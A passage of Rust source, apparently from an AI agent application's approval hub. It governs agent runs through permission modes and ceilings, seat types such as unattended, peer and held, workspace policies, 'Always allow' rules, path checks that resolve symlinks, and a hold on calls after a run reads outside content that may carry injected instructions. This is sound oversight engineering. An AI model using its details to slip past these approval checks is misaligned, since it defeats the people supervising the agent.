            None => field("title").unwrap_or(alone).to_string(),
        };
    }
    if tool == crate::connectors::APPROVAL_TOOL {
        let s = |k: &str| {
            input
                .get(k)
                .and_then(Value::as_str)
                .unwrap_or("?")
                .to_string()
        };
        let scope = connector_scope(input).as_str();
        let again = match cut_before(input) {
            true => ": begun before the last turn was cut, it may already have happened",
            false => "",
        };
        return format!("{} in {} ({scope}){again}", s("tool"), s("name"));
    }
    if tool == REQUEST_TOOLS {
        let wants = input.get("tool").and_then(Value::as_str).unwrap_or("?");
        return format!("Allow {wants} for this run");
    }
    if tool == THREAD_TOOL {
        let g = |k: &str| input.get(k).and_then(Value::as_str).map_or("", str::trim);
        let verb = match (g("action"), input.get("archived")) {
            ("message", _) => "Message thread",
            ("stop", _) => "Stop thread",
            ("archive", Some(Value::Bool(false))) => "Restore thread",
            ("archive", _) => "Archive thread",
            ("handoff", _) => "Hand off to thread",
            ("delegate", _) => "Start thread",
            ("commit", _) => "Commit thread",
            ("merge", _) => "Merge thread",
            ("discard", _) => "Discard thread",
            _ => "Change thread",
        };
        let said: String = g("prompt").chars().take(80).collect();
        let thread = format!("{verb} \"{}\"", g("title"));
        return match said.is_empty() {
            true => thread,
            false => format!("{thread}: {said}"),
        };
    }
    let t = ["command", "file_path", "url", "path", "pattern"]
        .iter()
        .find_map(|k| input.get(*k).and_then(Value::as_str));
    match t {
        Some(t) => format!("{tool}: {t}"),
        None => tool.to_string(),
    }
}

/// Called with each new always-allow rule so it can be saved.
type PersistFn = Box<dyn Fn(&str) + Send + Sync>;

/// The refusals kept for result cards at most.
const DECLINED_KEPT: usize = 200;

/// How one run is judged. An unattended run (an automation, a research swarm) has nobody to ask, so it is
/// judged as Ask, ignores "Always allow" rules and is never loosened by the chat's mode switch. A peer run (a prompt
/// from someone else in a peer chat, on this person's plan) keeps the mode this person set for that chat's agent: the
/// chat's mode switch never changes it, "Always allow" rules made in this person's own chats never answer it, and an
/// "Always allow" given to it is a yes for that call only. A device run is this person's own prompt sent from their
/// other paired computer in the link's chat: a peer run in every limit, whose questions wait for the asker's answer
/// (held like a held run's), and whose computer-use call asks instead of being refused.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
enum Seat {
    Attended,
    Peer,
    /// The person's own paired computer asked for the run: the held ms its questions wait for the asker's answer.
    Device(NonZeroU64),
    Unattended,
    Held(NonZeroU64),
    Declining,
}

impl Seat {
    /// A run a machine that is not this keyboard started (a peer's prompt, or the person's own paired
    /// computer's): judged like a peer's in every limit, never the person's own seat.
    fn remote(self) -> bool {
        matches!(self, Seat::Peer | Seat::Device(_))
    }
}

#[derive(Debug, Clone, Copy, PartialEq, Eq)]
struct RunPolicy {
    mode: Mode,
    seat: Seat,
    ceiling: Option<Mode>,
}

/// What governs one run, as the hub enforces it: the workspace's, the folder's, the person's and the Pilot's limits
/// folded into one record ([`ApprovalHub::effective_policy`]). The same limits give the same [`hash`](Self::hash) on
/// every machine, whatever the run's id.
#[derive(Debug, Clone, PartialEq, Serialize)]
pub struct EffectivePolicy {
    pub mode: Mode,
    /// Who can answer its questions: `attended`, `peer`, `device`, `unattended`, `held` or `declining`.
    pub seat: &'static str,
    pub ceiling: Option<Mode>,
    pub read_only: bool,
    /// The `ask_before` words, sorted.
    pub ask_before: Vec<String>,
    pub on_its_own: bool,
    pub workspace: Option<WorkspacePolicy>,
    /// Its setup and the tools that setup allows.
    pub setup: Option<(String, Vec<String>)>,
}

impl EffectivePolicy {
    pub fn hash(&self) -> String {
        crate::proof::sha256_hex(&crate::json_to_vec(self).unwrap_or_default())
    }
}

/// What a held run's questions do, for the store (so the owner sees them in "Waiting on you", across a restart).
#[derive(Debug, Clone, PartialEq)]
pub enum HeldEvent {
    Asked {
        request: ApprovalRequest,
        /// When it is denied unless answered (ms since the epoch).
        deadline_ms: i64,
    },
    Resolved {
        id: String,
        decision: Decision,
        /// Nobody answered within the hold.
        timed_out: bool,
    },
}

type HeldFn = Box<dyn Fn(&HeldEvent) + Send + Sync>;

fn epoch_ms() -> i64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map(|d| d.as_millis() as i64)
        .unwrap_or(0)
}

pub struct ApprovalHub {
    /// The mode of a run that has none of its own (what the chat's mode switch last set).
    mode: Mutex<Mode>,
    /// Each run's state keyed by run id (`RunState`): its policy, folders, limits and memory under
    /// one lock, so a child registers whole and `detach` forgets whole. `run_agent` registers every
    /// run, so starting a run never changes how another run is judged.
    states: Mutex<HashMap<String, RunState>>,
    always: Mutex<HashSet<String>>,
    /// The scope picked on a waiting card, by question id: true keeps its "Always allow" for the run's Pilot only.
    scopes: Mutex<HashMap<String, bool>>,
    questions: Mutex<BTreeMap<u64, Question>>,
    asks: mpsc::UnboundedSender<ApprovalRequest>,
    seq: AtomicU64,
    /// How many times each connector id was forgotten ([`forget_connector`](Self::forget_connector)), bumped only under
    /// `always`: the answer to a card asked before the latest forget writes no rule and no run memory (#1051).
    forgets: Mutex<HashMap<String, u64>>,
    /// Called with each new "Always allow" rule so it can be persisted (SQLite in the app and daemon).
    persist: Mutex<Option<PersistFn>>,
    /// Called when a held run asks and when that question ends ([`on_held`](Self::on_held)).
    held: Mutex<Option<HeldFn>>,
    /// What a declining run was refused, as (run id, label), until its card is made ([`take_declined`](Self::take_declined)).
    /// Outlives the run's own state: `take_declined` finds it by the thread the run id names, after `detach`.
    declined: Mutex<Vec<(String, String)>>,
    /// Rollback flag `setup_tools_enforced`: off, a setup's tool list is advice only, as before.
    setup_tools_enforced: std::sync::atomic::AtomicBool,
    /// An app's hub ([`refuse_unseated`](Self::refuse_unseated)): a run no start seated is refused, never judged at
    /// [`mode`](Self::mode).
    refuses_unseated: std::sync::atomic::AtomicBool,
}

/// Everything one run is judged by and remembers (`ApprovalHub::states`), dropped whole by `detach`: no
/// field is left over from a finished run. `policy` stays `None` until a seat setter registers the run
/// ([`ApprovalHub::has_policy`]): a sink or a granted tool alone is not a seat.
#[derive(Default)]
struct RunState {
    policy: Option<RunPolicy>,
    /// The Pilot it runs as, (id, name) ([`ApprovalHub::set_run_pilot_id`]): its own "Always allow" rules answer it.
    pilot_id: Option<(String, String)>,
    /// Computer use: the apps the person answered (true granted, false denied).
    grants: HashMap<String, bool>,
    connectors_seen: HashSet<String>,
    /// Who started it (`inherit_run`): a sub-agent's questions show in its lead's chat too.
    parent: Option<String>,
    root: Option<std::path::PathBuf>,
    /// The folder its agent CLI keeps its own scratch files in (`set_run_scratch`).
    scratch: Option<std::path::PathBuf>,
    /// The tools (`browser`, `computer`) the person turned on for it (`request_tools`).
    tools: std::collections::BTreeSet<String>,
    /// The chats a bot's run may read, when its starter narrowed them (`allow_chat_reads`).
    chat_scope: Option<crate::mychats::ChatScope>,
    /// The setup it runs as and the tools that setup allows (`set_run_setup_tools`).
    setup_tools: Option<(String, Vec<String>)>,
    /// Its Pilot's limits: read only, and the `ask_before` words (`set_run_pilot`).
    pilot: Option<(bool, Vec<String>)>,
    /// It is not a coding thread: every call that changes files is refused (`set_run_codes_elsewhere`). Never inherited:
    /// the coding thread it hands work to keeps every tool.
    codes_elsewhere: bool,
    /// Its Pilot has full autonomy (`set_run_on_its_own`): a question is answered Allow on its own
    /// and logged in the run's chat as one quiet row.
    on_its_own: bool,
    /// The file names it wrote (`written_names`): Auto asks before running one (`runs_written`).
    written: HashSet<String>,
    /// A device run's name for this computer, as the asking computer's cards show it (`set_run_device`).
    device_host: Option<String>,
    /// The workspace policy pinned to it (`set_run_workspace_policy`).
    ws_policy: Option<WorkspacePolicy>,
    /// What its workspace adds (`set_run_workspace_access`).
    ws_access: Option<crate::workspace_rules::WorkspaceAccess>,
    /// Its event stream; asks and answers are mirrored into the run's chat.
    sink: Option<mpsc::Sender<AgentEvent>>,
    /// Calls the owner already allowed once, by rule key (`grant_once`).
    once: HashSet<String>,
    /// Where it took content in from ([`outside`]) since the person last said yes to a call held for that.
    read_outside: HashSet<String>,
}

impl RunState {
    /// Its workspace holds it below Skip, by the admins' ceiling or by the workspace's own mode: no "Always allow" rule
    /// answers it and it never approves on its own.
    fn held_by_workspace(&self) -> bool {
        self.ws_policy
            .as_ref()
            .is_some_and(|p| p.highest_mode != Mode::Skip)
            || self
                .ws_access
                .as_ref()
                .is_some_and(|a| a.cap.is_some_and(|c| c != Mode::Skip))
    }
}

impl ApprovalHub {
    /// Returns the hub and the stream of questions for the UI.
    pub fn new(mode: Mode) -> (Arc<Self>, mpsc::UnboundedReceiver<ApprovalRequest>) {
        let (tx, rx) = mpsc::unbounded_channel();
        (
            Arc::new(Self {
                mode: Mutex::new(mode),
                states: Mutex::default(),
                always: Mutex::default(),
                scopes: Mutex::default(),
                questions: Mutex::default(),
                asks: tx,
                seq: AtomicU64::new(1),
                forgets: Mutex::default(),
                persist: Mutex::default(),
                held: Mutex::default(),
                declined: Mutex::default(),
                setup_tools_enforced: std::sync::atomic::AtomicBool::new(true),
                refuses_unseated: std::sync::atomic::AtomicBool::new(false),
            }),
            rx,
        )
    }
    pub fn mode(&self) -> Mode {
        *self.mode.lock().unwrap()
    }
    /// Make this an app's hub: from now on a question from a run no start seated ([`has_policy`](Self::has_policy)) is
    /// refused ([`Refusal::Unseated`]) instead of judged at the default mode, which is Full access when nothing is saved.
    /// Every hub the app or `seqd` makes for its runs calls it once, where it is made; a hub used as a library does not.
    pub fn refuse_unseated(&self) {
        self.refuses_unseated.store(true, Ordering::Relaxed);
    }
    /// The chat's mode switch: the default for runs without a mode of their own, and the mode of every
    /// attended run in flight (the switch always took effect mid-turn). Unattended runs keep Ask.
    pub fn set_mode(&self, m: Mode) {
        *self.mode.lock().unwrap() = m;
        for st in self.states.lock().unwrap().values_mut() {
            if let Some(p) = st.policy.as_mut().filter(|p| p.seat == Seat::Attended) {
                p.mode = effective_mode(m, p.ceiling);
            }
        }
    }
    /// Give `run_id` its own mode. Leaves every other run and the default alone.
    pub fn set_run_mode(&self, run_id: &str, mode: Mode) {
        self.put_policy(run_id, |ceiling| RunPolicy {
            mode: effective_mode(mode, ceiling),
            seat: Seat::Attended,
            ceiling,
        });
    }
    /// Replace the run's policy, keeping the ceiling its setup set: the lock is taken once, so no switch slips between.
    fn put_policy(&self, run_id: &str, make: impl FnOnce(Option<Mode>) -> RunPolicy) {
        let mut states = self.states.lock().unwrap();
        let st = states.entry(run_id.into()).or_default();
        let ceiling = st.policy.and_then(|p| p.ceiling);
        st.policy = Some(make(ceiling));
    }
    /// Cap `run_id` at its setup's mode: lowers it now and keeps every later switch (`set_mode`, `set_run_mode`) and
    /// child ([`inherit_run`](Self::inherit_run)) at or under it.
    pub fn set_run_ceiling(&self, run_id: &str, ceiling: Mode) {
        let mut states = self.states.lock().unwrap();
        let st = states.entry(run_id.into()).or_default();
        let mut p = st.policy.unwrap_or(RunPolicy {
            mode: self.mode(),
            seat: Seat::Attended,
            ceiling: None,
        });
        p.ceiling = Some(effective_mode(ceiling, p.ceiling));
        p.mode = effective_mode(p.mode, p.ceiling);
        st.policy = Some(p);
    }
    /// Pin the workspace's admin `policy` to `run_id` ([`crate::workspace_policy`]): the run is capped
    /// at its `highest_mode` like a setup's ceiling, its connector and plugin calls are checked
    /// against the allow lists, and computer use under a policy still asks in every mode. A second policy narrows the
    /// first ([`WorkspacePolicy::and`]): a run is held by every workspace pinned to it.
    pub fn set_run_workspace_policy(&self, run_id: &str, policy: &WorkspacePolicy) {
        {
            let mut states = self.states.lock().unwrap();
            let st = states.entry(run_id.into()).or_default();
            st.ws_policy = Some(match &st.ws_policy {
                Some(held) => held.and(policy),
                None => policy.clone(),
            });
        }
        self.set_run_ceiling(run_id, policy.highest_mode);
    }
    /// Pin what the run's workspace adds ([`crate::workspace_rules`]): its mode caps the run and every later switch and
    /// child, its Ask rules hold in every mode, and its Allow rules answer only as the run would without that cap. A
    /// second access narrows the first ([`crate::workspace_rules::WorkspaceAccess::and`]).
    pub fn set_run_workspace_access(
        &self,
        run_id: &str,
        access: &crate::workspace_rules::WorkspaceAccess,
    ) {
        let mut states = self.states.lock().unwrap();
        let st = states.entry(run_id.into()).or_default();
        st.ws_access = Some(match &st.ws_access {
            Some(held) => held.and(access),
            None => access.clone(),
        });
    }
    /// An Allow rule of the run's workspace names this call's act ([`allowed_act`]), the run has read nothing from
    /// outside (that content may have asked for it), it is the person's own attended run, and the Allow counts there
    /// ([`crate::workspace_rules::allow_counts`], what the Rules card offers by): on Full access after every ceiling, in a
    /// workspace on Auto. A friend's, a guest's, another computer's or an unattended run keeps every pin. It answers only
    /// the question Auto asks about that act ([`ApprovalHub::judge`]), after every other hold.
    fn rule_allows(&self, run_id: &str, tool: &str, input: &Value) -> bool {
        let Some((access, root)) = self
            .states
            .lock()
            .unwrap()
            .get(run_id)
            .filter(|st| st.read_outside.is_empty())
            .and_then(|st| Some((st.ws_access.clone()?, st.root.clone())))
        else {
            return false;
        };
        let bare = self.bare_policy(run_id);
        bare.seat == Seat::Attended
            && allowed_act(tool, input, root.as_deref()).is_some_and(|k| {
                access.allow.iter().any(|a| a == k)
                    && crate::workspace_rules::allow_counts(bare.mode, &access, k)
            })
    }
    /// The run's pinned workspace policy, if one was set.
    fn ws_policy(&self, run_id: &str) -> Option<WorkspacePolicy> {
        self.states
            .lock()
            .unwrap()
            .get(run_id)
            .and_then(|st| st.ws_policy.clone())
    }
    /// What the run's workspace policy refuses this call for, else `None` (the reason names the policy).
    pub fn workspace_tool_denial(&self, run_id: &str, tool: &str, input: &Value) -> Option<String> {
        self.ws_policy(run_id)?.tool_denial(tool, input)
    }
    /// Mark `run_id` unattended: Ask semantics, "Always allow" rules ignored (fail closed, nobody can answer).
    pub fn set_run_unattended(&self, run_id: &str) {
        self.put_policy(run_id, |ceiling| RunPolicy {
            mode: effective_mode(Mode::Ask, ceiling),
            seat: Seat::Unattended,
            ceiling,
        });
    }
    /// The run's folder (the chat's project folder): in Auto an edit runs without a question only inside it, and a peer
    /// run reads without asking only there. A run with none asks for every edit in Auto, and a peer run for every read.
    pub fn set_run_root(&self, run_id: &str, root: std::path::PathBuf) {
        self.states
            .lock()
            .unwrap()
            .entry(run_id.into())
            .or_default()
            .root = Some(root);
    }
    /// The folder [`set_run_root`](Self::set_run_root) gave `run_id` (or its parent passed down), if any.
    pub fn run_root(&self, run_id: &str) -> Option<std::path::PathBuf> {
        self.states
            .lock()
            .unwrap()
            .get(run_id)
            .and_then(|st| st.root.clone())
    }
    /// The folder the run's agent CLI keeps its own scratch files in, none of the person's (Claude Code:
    /// `<temp>/claude/<project slug>`, a scratchpad per session under it). In Auto a copy of files in the run's folder
    /// into it runs without a question ([`copies_into_scratch`]), and it counts as inside bounds like the run's folder: an
    /// edit of a file under it, and a test run or a copy whose absolute paths stay under it, run in Auto ([`inside_scratch`]).
    /// A path outside both, and a run with no scratch folder, ask. Reads were never held in Auto.
    pub fn set_run_scratch(&self, run_id: &str, dir: std::path::PathBuf) {
        self.states
            .lock()
            .unwrap()
            .entry(run_id.into())
            .or_default()
            .scratch = Some(dir);
    }
    /// The folder [`set_run_scratch`](Self::set_run_scratch) gave `run_id` (or its parent passed down), if any.
    pub fn run_scratch(&self, run_id: &str) -> Option<std::path::PathBuf> {
        self.states
            .lock()
            .unwrap()
            .get(run_id)
            .and_then(|st| st.scratch.clone())
    }
    /// Whether an edit writes only inside the run's folder: every path it names, and the `grantRoot` Codex asks to write
    /// under, resolves under the folder as the file system resolves it ([`resolve_in`]). No folder, a folder that is gone,
    /// or a path that cannot be read: never.
    fn edit_inside_root(&self, run_id: &str, input: &Value) -> bool {
        let Some(root) = self.run_root(run_id) else {
            return false;
        };
        let Ok(root) = std::fs::canonicalize(&root) else {
            return false;
        };
        let Some(mut paths) = edit_paths(input) else {
            return false;
        };
        match input.get("grantRoot") {
            None | Some(Value::Null) => {}
            Some(Value::String(g)) => paths.push(g.clone()),
            Some(_) => return false,
        }
        // The run's scratch folder is inside bounds like its project folder, for an absolute path.
        let scratch = self.run_scratch(run_id);
        paths.iter().all(|p| {
            resolve_in(&root, p).is_some_and(|full| full.starts_with(&root))
                || inside_scratch(p, scratch.as_deref())
        })
    }
    /// Whether a read-class call stays inside the run's folder: relative paths, and absolute ones that land under it as the
    /// file system resolves them ([`resolve_in`]: a junction or symlink inside that leads out is outside, 609; letter case
    /// as the disk reads it). A folder not on disk holds nothing to link through: judged by name. No folder: never.
    fn read_inside_root(&self, run_id: &str, tool: &str, input: &Value) -> bool {
        let Some(root) = self.run_root(run_id) else {
            return false;
        };
        let real = std::fs::canonicalize(&root).ok();
        let root = lexical(&root);
        let inside = |p: &str| {
            if p.starts_with('~') || p.contains('\0') {
                return false;
            }
            if let Some(real) = &real {
                // A Glob's wildcards are not names on disk: resolve what precedes them, and never climb after them.
                // Only a name (`Normal`) can be wild: a verbatim prefix's `\\?\` is a prefix, not a pattern.
                let wild = |c: &std::path::Component| matches!(c, std::path::Component::Normal(s) if s.to_string_lossy().contains(['*', '?', '[', '{']));
                let parts: Vec<_> = std::path::Path::new(p).components().collect();
                let cut = parts.iter().position(wild).unwrap_or(parts.len());
                if parts[cut..]
                    .iter()
                    .any(|c| matches!(c, std::path::Component::ParentDir))
                {
                    return false;
                }
                let lit: std::path::PathBuf = parts[..cut].iter().collect();
                let lit = lit.to_string_lossy();
                let lit = if lit.is_empty() { "." } else { &lit };
                return resolve_in(real, lit).is_some_and(|full| full.starts_with(real));
            }
            let path = std::path::Path::new(p);
            let full =
                if path.is_absolute() || p.starts_with('/') || p.as_bytes().get(1) == Some(&b':') {
                    lexical(path)
                } else {
                    lexical(&root.join(path))
                };
            full.starts_with(&root)
        };
        let mut seen = false;
        for k in ["file_path", "path", "notebook_path"] {
            if let Some(p) = input.get(k).and_then(Value::as_str) {
                seen = true;
                if !inside(p) {
                    return false;
                }
            }
        }
        // A Glob's pattern is a path too: it may not climb out or start somewhere else.
        if tool == "Glob" {
            if let Some(p) = input.get("pattern").and_then(Value::as_str) {
                seen = true;
                if !inside(p) {
                    return false;
                }
            }
        }
        // Grep with no path searches the run's own folder; a read that names no path at all is the folder's.
        let _ = seen;
        true
    }
    /// Mark `run_id` a peer run with the mode this person chose for that chat's agent: the person here still answers
    /// each question it asks, but nothing answers for them (no mode switch, no "Always allow" rule).
    pub fn set_run_peer(&self, run_id: &str, mode: Mode) {
        self.put_policy(run_id, |ceiling| RunPolicy {
            mode: effective_mode(mode, ceiling),
            seat: Seat::Peer,
            ceiling,
        });
    }
    /// Mark `run_id` a run this person's own linked computer asked for in the link's chat: a peer run in every
    /// limit, whose questions wait `hold_ms` for the asker's answer and are then denied, never allowed
    /// ([`Seat::Device`]). `host` is this computer's name as the asker's cards show it.
    pub fn set_run_device(&self, run_id: &str, mode: Mode, hold_ms: u64, host: Option<&str>) {
        self.put_policy(run_id, |ceiling| RunPolicy {
            mode: effective_mode(mode, ceiling),
            seat: Seat::Device(NonZeroU64::new(hold_ms.max(1)).unwrap()),
            ceiling,
        });
        if let Some(h) = host {
            self.states
                .lock()
                .unwrap()
                .entry(run_id.into())
                .or_default()
                .device_host = Some(h.into());
        }
    }
    /// Mark `run_id` held: unattended (Ask, no "Always allow" rules, no computer use, never loosened by the mode switch),
    /// but a question waits up to `hold_ms` for the owner instead of failing the run, then is denied.
    pub fn set_run_held(&self, run_id: &str, hold_ms: u64) {
        self.set_run_held_with_mode(run_id, hold_ms, Mode::Ask);
    }
    /// An unattended run judged in `mode`: whatever it still asks is held for `hold_ms`, then denied.
    pub fn set_run_held_with_mode(&self, run_id: &str, hold_ms: u64, mode: Mode) {
        self.put_policy(run_id, |ceiling| RunPolicy {
            mode: effective_mode(mode, ceiling),
            seat: Seat::Held(NonZeroU64::new(hold_ms.max(1)).unwrap()),
            ceiling,
        });
    }
    /// An unattended run that is never asked: what it would ask is refused at once and kept for its result card
    /// ([`take_declined`](Self::take_declined)), not held for an answer nobody is there to give. The permission ladder of a
    /// bot's run: `mode` Ask is read-only, Auto edits inside its folder, and push, delete, send and every edit outside the
    /// folder stay on the floor (they are the person's own, afterwards).
    pub fn set_run_declining(&self, run_id: &str, mode: Mode) {
        self.put_policy(run_id, |ceiling| RunPolicy {
            mode: effective_mode(mode, ceiling),
            seat: Seat::Declining,
            ceiling,
        });
    }
    pub fn is_declining(&self, run_id: &str) -> bool {
        self.policy_of(run_id).seat == Seat::Declining
    }
    /// What the runs of thread `thread` were refused so far, oldest first; taken, so the next card starts clean.
    pub fn take_declined(&self, thread: i64) -> Vec<String> {
        let mut all = self.declined.lock().unwrap();
        let (mine, rest): (Vec<_>, Vec<_>) = all
            .drain(..)
            .partition(|(run, _)| crate::runs::thread_id_from_run_id(run) == Some(thread));
        *all = rest;
        mine.into_iter().map(|(_, label)| label).collect()
    }
    pub fn is_held(&self, run_id: &str) -> bool {
        matches!(self.policy_of(run_id).seat, Seat::Held(_))
    }
    /// Called with each held run's question and its end (the app stores them).
    pub fn on_held(&self, f: impl Fn(&HeldEvent) + Send + Sync + 'static) {
        *self.held.lock().unwrap() = Some(Box::new(f));
    }
    fn held_event(&self, e: HeldEvent) {
        if let Some(f) = self.held.lock().unwrap().as_ref() {
            f(&e);
        }
    }
    /// The owner already said yes to this call (`rule_key`) for `run_id`: its next matching call is allowed once. Never
    /// computer use, which an unattended run does not get.
    pub fn grant_once(&self, run_id: &str, key: String) {
        self.states
            .lock()
            .unwrap()
            .entry(run_id.into())
            .or_default()
            .once
            .insert(key);
    }
    /// Whether the run was registered (`set_run_mode`, `set_run_ceiling`, `set_run_unattended`, `set_run_peer`,
    /// `set_run_device`, `set_run_held`, `set_run_held_with_mode`, `set_run_declining`, `inherit_run` from a
    /// registered parent); an unregistered one is judged by the chat's default and is never the person's own seat.
    pub fn has_policy(&self, run_id: &str) -> bool {
        self.states
            .lock()
            .unwrap()
            .get(run_id)
            .is_some_and(|st| st.policy.is_some())
    }
    /// The one record of everything that governs `run_id` now. `None` for a run the hub has no policy for.
    pub fn effective_policy(&self, run_id: &str) -> Option<EffectivePolicy> {
        let states = self.states.lock().unwrap();
        let st = states.get(run_id)?;
        let p = st.policy?;
        let (read_only, mut ask_before) = st.pilot.clone().unwrap_or_default();
        ask_before.sort();
        Some(EffectivePolicy {
            mode: p.mode,
            seat: match p.seat {
                Seat::Attended => "attended",
                Seat::Peer => "peer",
                Seat::Device(_) => "device",
                Seat::Unattended => "unattended",
                Seat::Held(_) => "held",
                Seat::Declining => "declining",
            },
            ceiling: p.ceiling,
            read_only,
            ask_before,
            on_its_own: st.on_its_own,
            workspace: st.ws_policy.clone(),
            setup: st.setup_tools.clone(),
        })
    }
    /// A run another machine's prompt started: a peer's, or this person's own paired computer's
    /// ([`Seat::remote`]). Everywhere that asks "is this run not the person's own seat" uses this.
    pub fn is_peer(&self, run_id: &str) -> bool {
        self.policy_of(run_id).seat.remote()
    }
    /// A run the person's own paired computer asked for ([`set_run_device`](Self::set_run_device)).
    pub fn is_device(&self, run_id: &str) -> bool {
        matches!(self.policy_of(run_id).seat, Seat::Device(_))
    }
    /// A run started by another run (a delegated side thread, and every spawn nested under it) is judged like its
    /// parent: when Skip is on for the parent, every sub-agent and nested spawn runs in Skip too,
    /// and an unattended, held or peer parent passes that on as well. The child gets the parent's effective policy,
    /// a parent with no entry hands nothing down: its child has none either ([`has_policy`](Self::has_policy)).
    pub fn inherit_run(&self, from: &str, to: &str) {
        // A parent nobody registered is nobody's seat, and so is its child.
        if !self.has_policy(from) {
            return;
        }
        let mut p = self.bare_policy(from);
        p.mode = effective_mode(p.mode, p.ceiling);
        let mut states = self.states.lock().unwrap();
        let (root, scratch, pilot, setup, read, ws, on_its_own, pilot_id) = states
            .get(from)
            .map(|src| {
                (
                    src.root.clone(),
                    src.scratch.clone(),
                    src.pilot.clone(),
                    src.setup_tools.clone(),
                    src.read_outside.clone(),
                    src.ws_policy.clone(),
                    src.on_its_own,
                    src.pilot_id.clone(),
                )
            })
            .unwrap_or_default();
        let access = states.get(from).and_then(|src| src.ws_access.clone());
        let st = states.entry(to.into()).or_default();
        // A sub-agent works for its lead's Pilot until it is set up as a Pilot of its own.
        if st.pilot_id.is_none() {
            st.pilot_id = pilot_id;
        }
        st.policy = Some(p);
        st.parent = Some(from.into());
        // A Full access lead's sub-thread is Full access too: it never asks what its lead would not.
        st.on_its_own |= on_its_own;
        // The workspace's lists bind what its lead starts: the ceiling came with the policy above,
        // the connector, plugin and computer-use rules come with this.
        if ws.is_some() {
            st.ws_policy = ws;
        }
        // So do its workspace's mode and rules.
        if access.is_some() {
            st.ws_access = access;
        }
        // Its brief was written by a run that had read this: what it does outside is held the same way.
        st.read_outside.extend(read);
        // It works in its parent's folder, so it is judged in that folder too.
        if root.is_some() {
            st.root = root;
        }
        if scratch.is_some() {
            st.scratch = scratch;
        }
        if let Some((read_only, words)) = pilot {
            let e = st.pilot.get_or_insert_with(|| (false, vec![]));
            e.0 |= read_only;
            for w in &words {
                if !e.1.contains(w) {
                    e.1.push(w.clone());
                }
            }
        }
        if let Some(t) = setup {
            st.setup_tools = Some(t);
        }
    }
    /// Where `run_id` read outside content from and no held call was allowed since ([`outside`]), sorted. The app keeps
    /// it for the chat's next turn, whose agent still has that content in front of it. `None`: a run the hub does not hold.
    pub fn read_outside(&self, run_id: &str) -> Option<Vec<String>> {
        let states = self.states.lock().unwrap();
        let mut places: Vec<String> = states.get(run_id)?.read_outside.iter().cloned().collect();
        places.sort();
        Some(places)
    }
    /// The chat's earlier turns read outside content from `places`: this run starts held for them.
    pub fn set_read_outside(&self, run_id: &str, places: Vec<String>) {
        if !places.is_empty() {
            let mut states = self.states.lock().unwrap();
            let st = states.entry(run_id.into()).or_default();
            st.read_outside.extend(places);
        }
    }
    /// The question `run_id` is waiting on the person for, if any.
    pub fn waiting_for(&self, run_id: &str) -> Option<String> {
        self.questions
            .lock()
            .unwrap()
            .values()
            .find(|q| q.request.run_id == run_id && matches!(q.phase, QuestionPhase::Waiting(_)))
            .map(|q| q.request.label.clone())
    }
    /// The sinks of the runs above `run_id` (its lead, the lead's lead), nearest first.
    fn ancestor_sinks(&self, run_id: &str) -> Vec<mpsc::Sender<AgentEvent>> {
        let states = self.states.lock().unwrap();
        let mut out = vec![];
        let mut at = run_id.to_string();
        let mut seen = HashSet::new();
        while let Some(p) = states.get(&at).and_then(|st| st.parent.as_ref()) {
            if !seen.insert(p.clone()) {
                break;
            }
            if let Some(s) = states.get(p).and_then(|st| st.sink.as_ref()) {
                out.push(s.clone());
            }
            at = p.clone();
        }
        out
    }
    /// The mode `run_id` is judged by: its own, else the default.
    pub fn run_mode(&self, run_id: &str) -> Mode {
        self.policy_of(run_id).mode
    }
    pub fn is_unattended(&self, run_id: &str) -> bool {
        matches!(
            self.policy_of(run_id).seat,
            Seat::Unattended | Seat::Held(_) | Seat::Declining
        )
    }
    /// The run's policy, held to its workspace's mode.
    fn policy_of(&self, run_id: &str) -> RunPolicy {
        let p = self.bare_policy(run_id);
        let states = self.states.lock().unwrap();
        match states.get(run_id).and_then(|st| st.ws_access.as_ref()) {
            Some(a) => RunPolicy {
                mode: crate::workspace_rules::applies(p.mode, a),
                ..p
            },
            None => p,
        }
    }
    /// The run's policy before its workspace's mode: what an Allow rule answers by.
    fn bare_policy(&self, run_id: &str) -> RunPolicy {
        if let Some(p) = self
            .states
            .lock()
            .unwrap()
            .get(run_id)
            .and_then(|st| st.policy)
        {
            return p;
        }
        RunPolicy {
            mode: self.mode(),
            seat: Seat::Attended,
            ceiling: None,
        }
    }
    pub fn always_rules(&self) -> Vec<String> {
        let mut v: Vec<_> = self.always.lock().unwrap().iter().cloned().collect();
        v.sort();
        v
    }
    /// The run runs as Pilot `id` (named `name`): an "Always allow" kept for that Pilot answers it, and its cards may
    /// keep one for it alone.
    pub fn set_run_pilot_id(&self, run_id: &str, id: &str, name: &str) {
        self.states
            .lock()
            .unwrap()
            .entry(run_id.into())
            .or_default()
            .pilot_id = Some((id.into(), name.into()));
    }
    fn pilot_of(&self, run_id: &str) -> Option<(String, String)> {
        self.states
            .lock()
            .unwrap()
            .get(run_id)
            .and_then(|st| st.pilot_id.clone())
    }
    /// What waiting card `id`'s "Always allow" may keep: why a yes covers that call only, or the Pilot it may be kept
    /// for alone and the scope picked so far. `None`: no such card is waiting.
    pub fn always_terms(&self, id: &str) -> Option<AlwaysTerms> {
        let n = id.strip_prefix("ap")?.parse::<u64>().ok()?;
        let (once, run) = {
            let questions = self.questions.lock().unwrap();
            let q = questions.get(&n).filter(|q| q.request.id == id)?;
            (q.once, q.request.run_id.clone())
        };
        let pilot = once.is_none().then(|| self.pilot_of(&run)).flatten();
        let pilot_only =
            pilot.is_some() && self.scopes.lock().unwrap().get(id).copied().unwrap_or(true);
        Some(AlwaysTerms {
            once,
            pilot,
            pilot_only,
        })
    }
    /// Pick the scope of waiting card `id`'s "Always allow": true keeps it for the asking run's Pilot only, false for
    /// every Pilot and agent. False when no such card waits.
    pub fn set_always_scope(&self, id: &str, pilot_only: bool) -> bool {
        if self.always_terms(id).is_none() {
            return false;
        }
        self.scopes.lock().unwrap().insert(id.into(), pilot_only);
        true
    }
    /// Whether a saved rule `key` answers `run_id`: one for every Pilot, or one kept for the run's own Pilot.
    fn ruled(&self, always: &HashSet<String>, run_id: &str, key: &str) -> bool {
        always.contains(key)
            || self
                .pilot_of(run_id)
                .is_some_and(|(p, _)| always.contains(&pilot_rule(&p, key)))
    }
    /// Keep "Always allow" `key` for `run_id`'s Pilot alone (`pilot_only` and a run with a Pilot) or for every Pilot.
    fn keep_rule(&self, run_id: &str, key: String, pilot_only: bool) {
        let rule = match self.pilot_of(run_id).filter(|_| pilot_only) {
            Some((p, _)) => pilot_rule(&p, &key),
            None => key,
        };
        self.add_always(rule);
    }
